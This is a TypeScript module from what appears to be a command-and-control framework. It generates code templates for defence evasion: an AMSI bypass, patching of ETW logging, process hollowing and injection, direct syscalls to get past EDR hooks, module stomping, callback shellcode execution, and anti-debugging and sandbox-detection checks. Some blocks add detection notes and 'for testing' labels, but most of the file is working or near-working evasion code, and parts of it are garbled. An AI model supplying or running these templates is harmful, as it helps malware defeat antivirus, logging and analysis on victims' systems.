// ============================================================================
// C2 Framework Lite - Evasion Techniques Module
// For Authorized Security Testing and Detection Testing Only
// ============================================================================

import type { EvasionTechnique, EvasionTechniqueInfo, EvasionConfig } from '../types.js';

/**
 * Complete evasion techniques database
 * Each technique includes detection information for blue team training
 */
export const EVASION_TECHNIQUES: Record<EvasionTechnique, EvasionTechniqueInfo> = {
  'string-obfuscation': {
    id: 'string-obfuscation',
    name: 'String Obfuscation',
    description: 'Encode or encrypt strings to avoid signature-based detection',
    category: 'obfuscation',
    detectionDifficulty: 'easy',
    mitreTechniques: ['T1027'],
    platforms: ['windows', 'linux', 'macos'],
    riskLevel: 'low'
  },
  'amsi-bypass': {
    id: 'amsi-bypass',
    name: 'AMSI Bypass',
    description: 'Disable or bypass Antimalware Scan Interface to prevent script scanning (FOR DETECTION TESTING)',
    category: 'anti-analysis',
    detectionDifficulty: 'medium',
    mitreTechniques: ['T1562.001'],
    platforms: ['windows'],
    riskLevel: 'high'
  },
  'sleep-obfuscation': {
    id: 'sleep-obfuscation',
    name: 'Sleep/Timer Obfuscation',
    description: 'Obfuscate sleep calls to evade sandbox time-based analysis',
    category: 'behavioral',
    detectionDifficulty: 'medium',
    mitreTechniques: ['T1497.003', 'T1027'],
    platforms: ['windows', 'linux'],
    riskLevel: 'low'
  },
  'process-hollowing': {
    id: 'process-hollowing',
    name: 'Process Hollowing',
    description: 'Create suspended process, replace code with malicious payload',
    category: 'memory',
    detectionDifficulty: 'hard',
    mitreTechniques: ['T1055.012'],
    platforms: ['windows'],
    riskLevel: 'critical'
  },
  'process-injection': {
    id: 'process-injection',
    name: 'Process Injection',
    description: 'Inject code into legitimate process memory space',
    category: 'memory',
    detectionDifficulty: 'hard',
    mitreTechniques: ['T1055'],
    platforms: ['windows', 'linux'],
    riskLevel: 'high'
  },
  'environment-keying': {
    id: 'environment-keying',
    name: 'Environment Keying',
    description: 'Check for specific environment conditions before executing payload',
    category: 'behavioral',
    detectionDifficulty: 'medium',
    mitreTechniques: ['T1497.003'],
    platforms: ['windows', 'linux', 'macos'],
    riskLevel: 'low'
  },
  'anti-debugging': {
    id: 'anti-debugging',
    name: 'Anti-Debugging Techniques',
    description: 'Detect and respond to debugger presence',
    category: 'anti-analysis',
    detectionDifficulty: 'hard',
    mitreTechniques: ['T1497.001', 'T1497.002'],
    platforms: ['windows', 'linux'],
    riskLevel: 'medium'
  },
  'sandbox-evasion': {
    id: 'sandbox-evasion',
    name: 'Sandbox/VM Evasion',
    description: 'Detect and evade analysis in virtualized environments',
    category: 'behavioral',
    detectionDifficulty: 'medium',
    mitreTechniques: ['T1497.003', 'T1497'],
    platforms: ['windows', 'linux', 'macos'],
    riskLevel: 'medium'
  },
  'etw-bypass': {
    id: 'etw-bypass',
    name: 'ETW Bypass',
    description: 'Disable Event Tracing for Windows logging',
    category: 'anti-analysis',
    detectionDifficulty: 'medium',
    mitreTechniques: ['T1562.006'],
    platforms: ['windows'],
    riskLevel: 'high'
  },
  'syscall-unhooking': {
    id: 'syscall-unhooking',
    name: 'Syscall Unhooking',
    description: 'Use direct syscalls to bypass user-mode API hooking',
    category: 'memory',
    detectionDifficulty: 'very-hard',
    mitreTechniques: ['T1562.001', 'T1562.008'],
    platforms: ['windows'],
    riskLevel: 'critical'
  },
  'module-stomping': {
    id: 'module-stomping',
    name: 'Module Stomping',
    description: 'Overwrite legitimate DLL memory with malicious code',
    category: 'memory',
    detectionDifficulty: 'very-hard',
    mitreTechniques: ['T1055.004'],
    platforms: ['windows'],
    riskLevel: 'critical'
  },
  'callback-hollowing': {
    id: 'callback-hollowing',
    name: 'Callback Hollowing',
    description: 'Hollow out callback functions for execution',
    category: 'memory',
    detectionDifficulty: 'very-hard',
    mitreTechniques: ['T1055.004'],
    platforms: ['windows'],
    riskLevel: 'critical'
  }
};

/**
 * Get all evasion techniques
 */
export function getAllEvasionTechniques(): EvasionTechniqueInfo[] {
  return Object.values(EVASION_TECHNIQUES);
}

/**
 * Get evasion technique by ID
 */
export function getEvasionTechnique(id: EvasionTechnique): EvasionTechniqueInfo | undefined {
  return EVASION_TECHNIQUES[id];
}

/**
 * Get evasion techniques by category
 */
export function getTechniquesByCategory(category: string): EvasionTechniqueInfo[] {
  return getAllEvasionTechniques().filter(t => t.category === category);
}

/**
 * Get evasion techniques by platform
 */
export function getTechniquesByPlatform(platform: string): EvasionTechniqueInfo[] {
  return getAllEvasionTechniques().filter(t => 
    t.platforms.includes(platform as 'windows' | 'linux' | 'macos')
  );
}

/**
 * Generate evasion code for a specific technique
 */
export function generateEvasionCode(technique: EvasionTechnique, options?: Record<string, unknown>): string {
  switch (technique) {
    case 'string-obfuscation':
      return generateStringObfuscationCode(options);
    case 'amsi-bypass':
      return generateAmsiBypassCode(options);
    case 'sleep-obfuscation':
      return generateSleepObfuscationCode(options);
    case 'process-hollowing':
      return generateProcessHollowingCode(options);
    case 'process-injection':
      return generateProcessInjectionCode(options);
    case 'environment-keying':
      return generateEnvironmentKeyingCode(options);
    case 'anti-debugging':
      return generateAntiDebuggingCode(options);
    case 'sandbox-evasion':
      return generateSandboxEvasionCode(options);
    case 'etw-bypass':
      return generateEtwBypassCode(options);
    case 'syscall-unhooking':
      return generateSyscallUnhookingCode(options);
    case 'module-stomping':
      return generateModuleStompingCode(options);
    case 'callback-hollowing':
      return generateCallbackHollowingCode(options);
    default:
      return '// Unknown technique';
  }
}

/**
 * Generate string obfuscation code
 */
function generateStringObfuscationCode(_options?: Record<string, unknown>): string {
  return `
// ============================================================================
// String Obfuscation Implementation - T1027
// ============================================================================
// Method 1: XOR Encoding
function xorDecode(encoded, key) {
    let result = '';
    for (let i = 0; i < encoded.length; i++) {
        result += String.fromCharCode(encoded.charCodeAt(i) ^ key.charCodeAt(i % key.length));
    }
    return result;
}

// Method 2: Base64 + Character Rotation
function decodeString(str) {
    return atob(str).split('').map(c => 
        String.fromCharCode(c.charCodeAt(0) - 1)
    ).join('');
}

// Method 3: Array-based string construction
const strings = {
    cmd: '\\x63\\x6d\\x64',
    powershell: '\\x70\\x73\\x68',
    // ... more strings
};
`;
}

/**
 * Generate AMSI bypass code pattern
 */
function generateAmsiBypassCode(_options?: Record<string, unknown>): string {
  return `
// ============================================================================
// AMSI Bypass Pattern - T1562.001 - FOR DETECTION TESTING ONLY
// WARNING: This is heavily monitored by modern EDR solutions
// ============================================================================

// PowerShell AMSI Bypass Patterns

// Pattern 1: Reflection-based (Common)
[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)

// Pattern 2: Memory Patching
$amsiAddr = [System.Runtime.InteropServices.Marshal]::GetDelegateForFunctionPointer(
    (Get-ProcAddress kernel32.dll GetModuleHandle),
    [func[Int32, IntPtr]
)(amsi)
# ... patch amsiScanBuffer to always return AMSI_RESULT_CLEAN

// Pattern 3: COM Interface Manipulation
$a = [Ref].Assembly.GetType('System.Management.Automation.AmsiUtils')
$b = a.GetField('amsiSession','NonPublic,Static')
$b.SetValue($null,$null)

// Detection Indicators:
// - Access to System.Management.Automation.AmsiUtils
// - Calls to amsi.dll exports
// - Memory writes to amsi.dll address space
// - Unusual reflection patterns in PowerShell logs
`;
}

/**
 * Generate sleep obfuscation code
 */
function generateSleepObfuscationCode(_options?: Record<string, unknown>): string {
  return `
// ============================================================================
// Sleep Obfuscation - T1497.003 / T1027
// ============================================================================

// Technique 1: Split Sleep with Activity
function stealthySleep(seconds) {
    const interval = 100; // ms
    const iterations = (seconds * 1000) / interval;
    
    for (let i = 0; i < iterations; i++) {
        // Perform benign activity during sleep
        if (i % 50 === 0) {
            // Simulate user activity
            Math.random(); 
        }
        // Short sleep
        Atomics.wait(new Int32Array(new SharedArrayBuffer(4)), 0, 0, interval);
    }
}

// Technique 2: Timer-based with Entropy Generation
function entropySleep(ms) {
    const start = Date.now();
    while (Date.now() - start < ms) {
        // Generate CPU activity that looks legitimate
        const buf = new Uint8Array(1024);
        crypto.getRandomValues(buf);
    }
}

// Technique 3: Event-based Sleep (Windows)
// Use WaitForSingleObject on events instead of Sleep()
// This avoids common sleep-scanning hooks
`;
}

/**
 * Generate process hollowing code template
 */
function generateProcessHollowingCode(_options?: Record<string, unknown>): string {
  return `
// ============================================================================
// Process Hollowing Template - T1055.012
// EDUCATIONAL PURPOSE ONLY - Demonstrates the concept
// ============================================================================

/*
Process Hollowing Steps:
1. Create target process in SUSPENDED state (CREATE_SUSPENDED)
2. Allocate memory in target process for malicious payload
3. Write payload to allocated memory
4. Set entry point to malicious code (modify ImageBaseAddress)
5. Resume thread execution

API Sequence:
- CreateProcessA/W (CREATE_SUSPENDED)
- NtUnmapViewOfSection (hollow out original image)
- VirtualAllocEx (allocate RWX memory)
- WriteProcessMemory (write payload)
- SetThreadContext (modify RIP/EIP to payload)
- ResumeThread (execute payload)

Target Processes Commonly Used:
- svchost.exe (service host)
- explorer.exe (shell)
- notepad.exe (common app)
- rundll32.exe (DLL loader)
*/

// Pseudocode representation:
function processHollow(targetPath, payloadBuffer) {
    // Step 1: Create suspended process
    const pi = createProcess(targetPath, CREATE_SUSPENDED);
    
    // Step 2: Unmap original image
    ntUnmapViewOfSection(pi.hProcess, baseAddress);
    
    // Step 3: Allocate memory for payload
    const remoteMem = virtualAllocEx(pi.hProcess, null, 
                                     payloadBuffer.length, 
                                     MEM_COMMIT | MEM_RESERVE, 
                                     PAGE_EXECUTE_READWRITE);
    
    // Step 4: Write payload
    writeProcessMemory(pi.hProcess, remoteMem, payloadBuffer, payloadBuffer.length);
    
    // Step 5: Modify context to point to payload
    const ctx = getThreadContext(pi.hThread);
    ctx.EAX = remoteMem + entryPointOffset; // x86
    // or ctx.Rip = remoteMem + entryPointOffset; // x64
    setThreadContext(pi.hThread, ctx);
    
    // Step 6: Execute
    resumeThread(pi.hThread);
}

// Detection Methods:
// - Suspended process creation followed by memory operations
// - RWX memory allocation in legitimate processes
// - Thread context modification after process creation
// - Anomalous parent-child process relationships
`;
}

/**
 * Generate process injection code template
 */
function generateProcessInjectionCode(_options?: Record<string, unknown>): string {
  return `
// ============================================================================
// Process Injection Techniques - T1055
// EDUCATIONAL PURPOSE ONLY
// ============================================================================

/*
Multiple Injection Methods:

1. Classic VirtualAllocEx + CreateRemoteThread
   - Allocate memory in target
   - Write shellcode
   - Create thread at shellcode address
   
2. QueueUserAPC Injection
   - Queue APC to target thread
   - Thread executes APC when alertable
   
3. Early Bird Injection
   - Create process suspended
   - Queue APC before main execution
   - Resume thread
   
4. Thread Hijacking
   - Suspend target thread
   - Modify thread context to point to shellcode
   - Resume thread
   
5. MapViewOfFile Injection
   - Create shared memory section
   - Both processes map same section
   - Target executes from mapped view
*/

// Example: VirtualAllocEx Injection
function injectViaVirtualAllocEx(pid, shellcode) {
    const hProcess = openProcess(PROCESS_ALL_ACCESS, false, pid);
    
    const rBuffer = virtualAllocEx(hProcess, null, shellcode.length,
                                   MEM_RESERVE | MEM_COMMIT, PAGE_EXECUTE_READ);
    
    writeProcessMemory(hProcess, rBuffer, shellcode, shellcode.length, null);
    
    const hThread = createRemoteThread(hProcess, null, 0, rBuffer, null, 0, null);
    
    waitForSingleObject(hThread, INFINITE);
    
    closeHandle(hThread);
    closeHandle(hProcess);
}
`;
}

/**
 * Generate environment keying code
 */
function generateEnvironmentKeyingCode(_options?: Record<string, unknown>): string {
  return `
// ============================================================================
// Environment Keying / Domain Check - T1497.003
// ============================================================================

function checkEnvironment() {
    // Check 1: Username
    const username = Environment.UserName;
    const suspiciousUsers = ['admin', 'test', 'lab', 'sandbox', 'user'];
    if (suspiciousUsers.some(u => username.toLowerCase().includes(u))) {
        return false;
    }
    
    // Check 2: Computer name patterns
    const computerName = Environment.MachineName;
    const vmPatterns = [/DESKTOP-[A-Z0-9]{7}/, /WIN-[A-Z0-9]{8}/, /PC-/];
    if (vmPatterns.some(p => p.test(computerName))) {
        return false;
    }
    
    // Check 3: MAC address prefixes (VM vendors)
    const macAddresses = getMacAddresses();
    const vmMacPrefixes = [
        '00:0C:29', '00:50:56',  // VMware
        '08:00:27',               // VirtualBox
        '52:54:00',               // QEMU/KVM
        '00:15:5D'                // Hyper-V
    ];
    
    // Check 4: Installed software (analysis tools)
    const analysisTools = [
        'wireshark', 'procmon', 'procexp', 'x64dbg',
        'ida', 'fiddler', 'charles', 'processhacker'
    ];
    
    // Check 5: Hardware info (VM artifacts)
    const biosInfo = getBiosInfo();
    const vmStrings = ['vmware', 'virtualbox', 'qemu', 'vbox', 'hyper-v'];
    
    // Check 6: Timing checks (debugger detection)
    const start = performance.now();
    // Do some work...
    const elapsed = performance.now() - start;
    if (elapsed > expectedTime * 10) {
        return false; // Possible debugger/slow VM
    }
    
    return true; // Environment looks safe
}
`;
}

/**
 * Generate anti-debugging code
 */
function generateAntiDebuggingCode(_options?: Record<string, unknown>): string {
  return `
// ============================================================================
// Anti-Debugging Techniques - T1497.001/.002
// ============================================================================

// Windows Anti-Debugging Methods

// Method 1: IsDebuggerPresent API
if (IsDebuggerPresent()) {
    exit(-1);
}

// Method 2: PEB BeingDebugged flag
#ifdef _WIN64
PBYTE pBeingDebugged = (PBYTE)__readgsqword(0x60) + 0xBC;
#else
PBYTE pBeingDebugged = (PBYTE)__readfsdword(0x30) + 0x2;
#endif
if (*pBeingDebugged) {
    exit(-1);
}

// Method 3: NtGlobalFlag check
#ifdef _WIN64
DWORD flags = *(PDWORD)(__readgsqword(0x60) + 0xBC);
#else
DWORD flags = *(PDWORD)(__readfsdword(0x30) + 0x68);
#endif
if (flags & 0x70) { // FLG_HEAP_ENABLE_TAIL_CHECK | FLG_HEAP_ENABLE_FREE_CHECK | etc.
    exit(-1);
}

// Method 4: CheckRemoteDebuggerPresent
BOOL isDebugged = FALSE;
CheckRemoteDebuggerPresent(GetCurrentProcess(), &isDebugged);
if (isDebugged) exit(-1);

// Method 5: NtQueryInformationProcess (ProcessDebugPort)
DWORD debugPort = 0;
NtQueryInformationProcess(GetCurrentProcess(), ProcessDebugPort, &debugPort, sizeof(DWORD), NULL);
if (debugPort != 0) exit(-1);

// Method 6: Timing-based detection
DWORD start = GetTickCount();
// Do some operation
DWORD end = GetTickCount();
if ((end - start) > threshold) exit(-1); // Debugger slows execution

// Method 7: INT 2dh (software breakpoint exception handling)
__try {
    __asm int 0x2d
} except (EXCEPTION_EXECUTE_HANDLER) {
    // If we're here without proper handling, no debugger
}

// Method 8: Hardware breakpoint registers
CONTEXT ctx;
ctx.ContextFlags = CONTEXT_DEBUG_REGISTERS;
GetThreadContext(GetCurrentThread(), &ctx);
if (ctx.Dr0 || ctx.Dr1 || ctx.Dr2 || ctx.Dr3) exit(-1); // HW breakpoints set
`;
}

/**
 * Generate sandbox evasion code
 */
function generateSandboxEvasionCode(_options?: Record<string, unknown>): string {
  return `
// ============================================================================
// Sandbox/VM Evasion - T1497.003
// ============================================================================

// Comprehensive Sandbox Detection

class SandboxDetector {
    async detect() {
        const results = [];
        
        results.push(await this.checkHardware());
        results.push(this.checkRegistry());
        results.push(this.checkProcesses());
        results.push(this.checkNetwork());
        results.push(this.checkFiles());
        results.push(this.checkTiming());
        results.push(this.checkUserInteraction());
        
        return results.some(r => r === true); // Return true if any check indicates sandbox
    }
    
    async checkHardware() {
        // Check CPU cores (sandboxes often have few cores)
        if (navigator.hardwareConcurrency <= 2) return true;
        
        // Check device memory
        if (navigator.deviceMemory < 2) return true; // Less than 2GB
        
        // Check screen resolution (common sandbox resolutions)
        const w = screen.width;
        const h = screen.height;
        if ([800, 1024, 1280].includes(w) && [600, 768, 800].includes(h)) return true;
        
        return false;
    }
    
    checkRegistry() {
        // Windows registry checks (would need native module)
        // HKLM\\SOFTWARE\\VMware, Inc.\\VMware Tools
        // HKLM\\SOFTWARE\\Oracle\\VirtualBox Guest Additions
        // HKLM\\SYSTEM\\ControlSet001\\Services\\VBoxService
        return false;
    }
    
    checkProcesses() {
        // Look for analysis tool processes
        const tools = [
            'wireshark', 'procmon', 'procmon64', 'procexp', 'procexp64',
            'x64dbg', 'ollydbg', 'ida64', 'idaq64', 'fiddler',
            'charles', 'dumpcap', 'tcpdump', 'processhacker',
            'vboxservice', 'vboxtray', 'vmtoolsd', 'vmwaretray'
        ];
        // Would need system access to enumerate processes
        return false;
    }
    
    checkNetwork() {
        // Check for common sandbox DNS names
        const sandboxDomains = ['sandbox', 'malware-analysis', 'cuckoo', 'anubis', 'joebox'];
        // Also check IP ranges known to be used by sandboxes
        return false;
    }
    
    checkFiles() {
        // Check for analysis tool installations
        const paths = [
            'C:\\\\Program Files\\\\Wireshark',
            'C:\\\\Tools\\\\Sysinternals Suite',
            'C:\\\\Analysis',
            'C:\\\\malware',
            '/usr/bin/wireshark',
            '/opt/fsecure'
        ];
        return false;
    }
    
    checkTiming() {
        // Accelerated timing indicates emulation
        const start = Date.now();
        let sum = 0;
        for (let i = 0; i < 100000; i++) {
            sum += Math.sqrt(i);
        }
        const elapsed = Date.now() - start;
        return elapsed < 10; // Too fast = likely emulated
    }
    
    checkUserInteraction() {
        // Sandboxes often don't have real mouse movement history
        // Check for natural-looking input patterns
        return false;
    }
}
`;
}

/**
 * Generate ETW bypass code
 */
function generateEtwBypassCode(_options?: Record<string, unknown>): string {
  return `
// ============================================================================
// ETW Bypass - T1562.006
// Disables Event Tracing for Windows
// ============================================================================

// PowerShell ETW Bypass
function Disable-EtwLogging {
    # Method 1: Block ETW providers via .NET reflection
    try {
        [Ref].Assembly.GetType('System.Diagnostics.Tracing.EventSource').GetField('m_eventSources', 'NonPublic,Static').SetValue($null, [hashtable]::new())
    } catch {}
    
    # Method 2: Disable ETW for current process
    $etwMethods = @(
        'EtwEventWrite',
        'EtwEventWriteFull',
        'EtwEventWriteTransfer'
    )
    
    # Method 3: Patch ETW functions in ntdll
    # Find EtwEventWrite, patch first bytes with RET (0xC3)
    
    # Method 4: Disable specific providers
    $providersToDisable = @(
        '{E13C0D23-CCBC-4E12-931B-D9CC2EEE82E1}', # Microsoft-Windows-PowerShell
        '{57A28ADF-175D-4E16-B40F-0F964241D123}'  # Microsoft-Antimalware-Scan-Interface
    )
}

// Native Code Approach (C/C++)
void DisableETW() {
    // Find ntdll!EtwEventWriteFull
    HMODULE hNtdll = GetModuleHandle(L"ntdll.dll");
    FARPROC pEtwEventWriteFull = GetProcAddress(hNtdll, "EtwEventWriteFull");
    
    if (pEtwEventWriteFull) {
        // Change memory protection
        DWORD oldProtect;
        VirtualProtect(pEtwEventWriteFull, 1, PAGE_EXECUTE_READWRITE, &oldProtect);
        
        // Patch with RET instruction (0xC3)
        *(BYTE*)pEtwEventWriteFull = 0xC3;
        
        // Restore protection
        VirtualProtect(pEtwEventWriteFull, 1, oldProtect, &oldProtect);
    }
    
    // Alternative: Disable ETW registration
    // Patch EtwNotificationRegister to return immediately
}
`;
}

/**
 * Generate syscall unhooking code
 */
function generateSyscallUnhookingCode(_options?: Record<string, unknown>): string {
  return `
// ============================================================================
// Direct Syscalls / Unhooking - T1562.001 / T1562.008
// Bypasses user-mode API hooking by using direct syscalls
// ============================================================================

/*
Concept:
- User-mode APIs (ntdll.dll) can be hooked by security products
- Direct syscalls go straight to kernel, bypassing hooks
- Requires:
  1. Syscall stub assembly
  2. Dynamic syscall number resolution (for version portability)
  3. Proper stack setup for each syscall

Implementation Steps:
1. Resolve ntdll base address
2. Parse export table to find syscall numbers
3. Generate syscall stubs dynamically
4. Use stubs instead of hooked APIs
*/

// Example: Direct NtAllocateVirtualMemory
EXTERN_C NTSTATUS Syscall_NtAllocateVirtualMemory(
    HANDLE ProcessHandle,
    PVOID* BaseAddress,
    ULONG_PTR ZeroBits,
    PSIZE_T RegionSize,
    ULONG AllocationType,
    ULONG Protect
) {
    // Syscall number for NtAllocateVirtualMemory (varies by Windows version)
    // Must be resolved dynamically
    const DWORD syscallNumber = 0x18; // Example value
    
    __asm {
        mov r10, rcx          ; Move 4th param to r10 (x64 calling convention)
        mov eax, syscallNumber ; Load syscall number
        syscall               ; Execute syscall
        ret                   ; Return
    }
}

// Dynamic Syscall Number Resolution
DWORD ResolveSyscallNumber(LPCSTR functionName) {
    // Get ntdll base
    BYTE* ntdllBase = (BYTE*)GetModuleHandleA("ntdll.dll");
    
    // Parse PE headers
    IMAGE_DOS_HEADER* dosHeader = (IMAGE_DOS_HEADER*)ntdllBase;
    IMAGE_NT_HEADERS* ntHeaders = (IMAGE_NT_HEADERS*)(ntdllBase + dosHeader->e_lfanew);
    
    // Export directory
    DWORD exportRVA = ntHeaders->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT].VirtualAddress;
    IMAGE_EXPORT_DIRECTORY* exportDir = (IMAGE_EXPORT_DIRECTORY*)(ntdllBase + exportRVA);
    
    // Find function
    DWORD* nameTable = (DWORD*)(ntdllBase + exportDir->AddressOfNames);
    WORD* ordinalTable = (WORD*)(ntdllBase + exportDir->AddressOfNameOrdinals);
    DWORD* functionTable = (DWORD*)(ntdllBase + exportDir->AddressOfFunctions);
    
    for (DWORD i = 0; i < exportDir->NumberOfNames; i++) {
        char* name = (char*)(ntdllBase + nameTable[i]);
        if (strcmp(name, functionName) == 0) {
            // Found it - now extract syscall number
            BYTE* funcAddr = ntdllBase + functionTable[ordinalTable[i]];
            
            // Syscall number is typically 18 bytes into the function
            // Pattern: 4C 8B D1 B8 XX XX XX 00 0F 05 C3
            //                          ^^^^^^^^^^^^ syscall number
            
            if (funcAddr[4] == 0xB8) { // mov eax, imm32
                return *(DWORD*)(funcAddr + 5);
            }
        }
    }
    
    return 0; // Not found
}
`;
}

/**
 * Generate module stomping code
 */
function generateModuleStompingCode(_options?: Record<string, unknown>): string {
  return `
// ============================================================================
// Module Stomping - T1055.004
// Overwrite legitimate DLL's code section with malicious payload
// ============================================================================

/*
Module Stomping Concept:
1. Load legitimate DLL (e.g., amdll64.dll, wpnappsrv.dll)
2. Find the DLL's code section (.text)
3. Change memory permissions to RWX
4. Overwrite code section with malicious payload
5. Execute from "legitimate" module

Benefits:
- Payload appears to be part of trusted module
- May bypass some security checks looking at module list
- Harder to identify malicious memory region
*/

bool ModuleStomp(const wchar_t* targetDll, void* payload, size_t payloadSize) {
    // Step 1: Load target DLL
    HMODULE hTarget = LoadLibraryEx(targetDll, NULL, DONT_RESOLVE_DLL_REFERENCES);
    if (!hTarget) return false;
    
    // Step 2: Get DLL headers
    DOS_HEADER* dosHdr = (DOS_HEADER*)hTarget;
    NT_HEADERS* ntHdr = (NT_HEADERS*)((BYTE*)hTarget + dosHdr->e_lfanew);
    
    // Step 3: Find .text section
    SECTION_HEADER* textSection = nullptr;
    for (int i = 0; i < ntHdr->FileHeader.NumberOfSections; i++) {
        SECTION_HEADER* sec = &ntHdr->OptionalHeader.DataDirectory[i]; // Simplified
        if (memcmp(sec->Name, ".text", 5) == 0) {
            textSection = sec;
            break;
        }
    }
    
    if (!textSection) return false;
    
    // Step 4: Calculate actual address of .text
    void* textAddr = (BYTE*)hTarget + textSection->VirtualAddress;
    size_t textSize = textSection->SizeOfRawData;
    
    if (payloadSize > textSize) return false; // Payload too large
    
    // Step 5: Change memory protections
    DWORD oldProtect;
    if (!VirtualProtect(textAddr, textSize, PAGE_EXECUTE_READWRITE, &oldProtect)) {
        return false;
    }
    
    // Step 6: Overwrite with payload
    memcpy(textAddr, payload, payloadSize);
    
    // Optional: Restore original protections (but keep executable)
    // VirtualProtect(textAddr, textSize, PAGE_EXECUTE_READ, &oldProtect);
    
    return true;
}

// Target DLLs commonly used for stomping:
// - amdll64.dll (AMD driver)
// - wpnappserv.dll (Windows Push Notification)
// - devobj.dll (Device Setup)
// - dwmapi.dll (Desktop Window Manager)
// - dbghelp.dll (Debug Help)
`;
}

/**
 * Generate callback hollowing code
 */
function generateCallbackHollowingCode(_options?: Record<string, unknown>): string {
  return `
// ============================================================================
// Callback Hollowing - T1055.004
// Hollow out callback/enumeration functions for execution
// ============================================================================

/*
Callback Hollowing Concept:
1. Find a function that uses callbacks (EnumWindows, EnumFonts, etc.)
2. Set up a callback that will be called by the OS
3. Before callback is invoked, modify its code to point to shellcode
4. When OS invokes the "callback", shellcode executes

This is similar to hardware breakpoint-based injection but uses
the OS's own callback mechanism.
*/

// Example: EnumWindows Callback Hollowing

// Global storage for our payload
unsigned char g_payload[] = { /* shellcode */ };
size_t g_payloadSize = sizeof(g_payload);

// The callback function we'll hollow out
BOOL CALLBACK EnumWindowsCallback(HWND hwnd, LPARAM lParam) {
    // This will be overwritten with shellcode
    return TRUE;
}

void ExecuteViaCallbackHollowing() {
    // Step 1: Get address of callback
    void* callbackAddr = (void*)EnumWindowsCallback;
    
    // Step 2: Make memory writable
    DWORD oldProtect;
    VirtualProtect(callbackAddr, g_payloadSize, PAGE_EXECUTE_READWRITE, &oldProtect);
    
    // Step 3: Overwrite callback with shellcode
    memcpy(callbackAddr, g_payload, g_payloadSize);
    
    // Step 4: Trigger enumeration (which calls our "callback")
    EnumWindows(EnumWindowsCallback, 0);
    
    // Note: The shellcode must properly handle the callback's calling convention
    // and clean up the stack appropriately
}

// Other useful callback targets:
// - EnumChildWindows
// - EnumDesktopWindows
// - EnumFonts
// - EnumFontFamilies
// - EnumDisplayMonitors
// - EnumObjects (GDI)
// - EnumSystemLanguageGroups
// - EnumDateFormats
// - EnumPageFiles
`;
}

/**
 * Validate evasion configuration
 */
export function validateEvasionConfig(config: EvasionConfig): { valid: boolean; warnings: string[] } {
  const warnings: string[] = [];
  
  const technique = EVASION_TECHNIQUES[config.technique];
  if (!technique) {
    return { valid: false, warnings: ['Unknown technique'] };
  }
  
  // Add risk-based warnings
  if (technique.riskLevel === 'critical') {
    warnings.push(`${technique.name} is extremely high risk and easily detected by advanced EDR`);
  }
  if (technique.riskLevel === 'high') {
    warnings.push(`${technique.name} is high risk and may trigger alerts`);
  }
  
  // Platform-specific warnings
  if (technique.id === 'amsi-bypass') {
    warnings.push('AMSI bypass attempts are logged by Windows Security');
  }
  if (technique.id === 'etw-bypass') {
    warnings.push('ETW disablement may be detected by security monitoring');
  }
  
  return { valid: true, warnings };
}
